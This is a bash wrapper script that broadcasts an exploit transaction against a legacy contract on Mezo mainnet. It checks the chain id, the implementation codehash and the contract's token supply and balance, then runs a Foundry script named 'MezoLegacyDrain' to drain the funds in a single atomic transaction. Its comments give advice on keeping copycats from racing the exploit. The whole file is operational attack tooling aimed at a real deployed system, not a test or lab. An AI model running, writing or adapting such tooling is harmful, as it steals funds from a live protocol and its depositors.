#!/usr/bin/env bash
# EX-04 Mezo mainnet submission wrapper (chain id 31612).
# Mezo is a Cosmos-SDK EVM validator chain with no known Flashbots Protect / MEV-Blocker
# private mempool endpoint. The exploit is a single atomic constructor transaction; submit
# through a trusted/own validator RPC or the public RPC with a priority gas price and accept
# public CometBFT mempool exposure. Copycats cannot steal an already-included tx, but can race
# inclusion if they see the signed tx; do not broadcast from an untrusted shared hotspot.
set -euo pipefail
cd "$(dirname "$0")"

: "${PRIVATE_KEY:?set PRIVATE_KEY in env only (never commit)}"
[ "${CONFIRM_BROADCAST:-NO}" = "YES" ] || { echo "ABORT: set CONFIRM_BROADCAST=YES" >&2; exit 1; }
[ "${CONFIRM_MEZO_MAINNET:-NO}" = "YES" ] || { echo "ABORT: set CONFIRM_MEZO_MAINNET=YES" >&2; exit 1; }
RPC="${PRIVATE_RPC_URL:-${MEZO_RPC_URL:-${RPC_URL:-}}}"
[ -n "$RPC" ] || { echo "ABORT: set MEZO_RPC_URL / RPC_URL (and optional PRIVATE_RPC_URL for a trusted/own node)" >&2; exit 1; }

CHAIN=$(cast chain-id --rpc-url "$RPC")
[ "$CHAIN" = "31612" ] || { echo "ABORT: chain id $CHAIN != 31612 (Mezo mainnet)" >&2; exit 1; }
LEG=0x7D807e9CE1ef73048FEe9A4214e75e894ea25914
IMPL=0x3106675EDE4A64d70131247466FD8704A3d42123
IMPL_HASH=0xc9a6627aed090eca888d930de87817834bfe468129d98c4d9f8da6f199025e01
HASH=$(cast keccak "$(cast code "$IMPL" --rpc-url "$RPC")")
[ "$HASH" = "$IMPL_HASH" ] || { echo "ABORT: implementation codehash changed" >&2; exit 1; }
SUPPLY=$(cast call "$LEG" "supply()(uint256)" --rpc-url "$RPC" --json | jq -r '.[0]')
BAL=$(cast call 0x7b7C000000000000000000000000000000000000 "balanceOf(address)(uint256)" "$LEG" --rpc-url "$RPC" --json | jq -r '.[0]')
[ "$SUPPLY" = "960000000000000" ] && [ "$BAL" = "960000000000000" ] || { echo "ABORT: legacy supply/balance changed" >&2; exit 1; }
echo "Preflight OK: Mezo chain_id=31612, legacy supply/balance=960000000000000 wei, codehash OK"
echo "No private mempool endpoint is known for Mezo; submitting single atomic constructor tx via RPC."
echo "Alternatives: own/trusted validator RPC, direct eth_sendRawTransaction with priority fee; see README."
read -r -p "Type BROADCAST to continue on Mezo mainnet: " ok
[ "$ok" = "BROADCAST" ] || { echo "aborted"; exit 1; }
GAS_LIMIT="${GAS_LIMIT:-6000000}"
mkdir -p /tmp/ex04_mezo_broadcast
FOUNDRY_OUT="${FOUNDRY_OUT:-/tmp/ex04_mezo_out}" \
FOUNDRY_CACHE_PATH="${FOUNDRY_CACHE_PATH:-/tmp/ex04_mezo_cache}" \
FOUNDRY_BROADCAST=/tmp/ex04_mezo_broadcast \
  forge script script/MezoLegacyDrain.s.sol:MezoLegacyDrain \
  --rpc-url "$RPC" --broadcast --skip-simulation --gas-limit "$GAS_LIMIT" -vvv
